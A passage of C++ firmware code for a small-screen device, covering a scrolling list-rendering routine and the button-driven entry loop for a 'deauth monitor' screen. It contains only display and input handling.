  if (selected >= scrollOffset + visible) scrollOffset = selected - visible + 1;
  if (scrollOffset < 0) scrollOffset = 0;

  tft.fillRect(x, y, w, h, TFT_BLACK);
  for (int i = 0; i < visible && i + scrollOffset < count; ++i) {
    int idx = i + scrollOffset;
    int rowY = y + i * itemH;
    bool sel = (idx == selected);
    if (sel) tft.fillRoundRect(x + 2, rowY + 2, w - 4, itemH - 4, 3, bruceConfig.priColor);
    tft.setTextSize(1);
    tft.setTextDatum(TL_DATUM);
    tft.setTextColor(sel ? TFT_WHITE : TFT_LIGHTGREY, TFT_BLACK);
    tft.drawString(items[idx].label ? items[idx].label : "", x + 6, rowY + 6);
    if (items[idx].value.length() > 0) {
      tft.setTextDatum(TR_DATUM);
      tft.setTextColor(sel ? TFT_CYAN : TFT_DARKGREY, TFT_BLACK);
      tft.drawString(items[idx].value.c_str(), x + w - 6, rowY + 6);
    }
  }
  if (count > visible) {
    int sbX = x + w - 3, trackH = visible * itemH;
    tft.fillRect(sbX, y, 3, trackH, 0x2104);
    int sbH = max(8, trackH * visible / count);
    int sbY = (trackH - sbH) * scrollOffset / max(1, count - visible);
    tft.fillRect(sbX, y + sbY, 3, sbH, bruceConfig.priColor);
  }
  int footerTop = y + bodyH;
  tft.drawFastHLine(x, footerTop, w, TFT_DARKGREY);
  tft.setTextDatum(BC_DATUM);
  tft.setTextColor(TFT_DARKGREY, TFT_BLACK);
  tft.drawString(hint, x + w / 2, y + h - 1);
  tft.setTextDatum(TL_DATUM);
}

// ─────────────────────────────────────────────────────────────
// Public entry
// ─────────────────────────────────────────────────────────────
void run_deauth_monitor() {
  static DeauthMonitorScreen* screen = nullptr;
  if (screen) return;
  screen = new DeauthMonitorScreen();
  screen->onInit();
  while (true) {
    if (check(BtnUp))    { screen->handleInput(0); delay(10); }
    if (check(BtnDown))  { screen->handleInput(1); delay(10); }
    if (check(BtnLeft))  { screen->handleInput(2); delay(10); }
    if (check(BtnRight)) { screen->handleInput(3); delay(10); }
    if (check(BtnSelect)){ screen->handleInput(4); delay(10); }
    if (check(BtnBack))  { screen->handleInput(5); delay(10); break; }
    screen->onUpdate();
    delay(10);
  }
  delete screen;
  screen = nullptr;
}
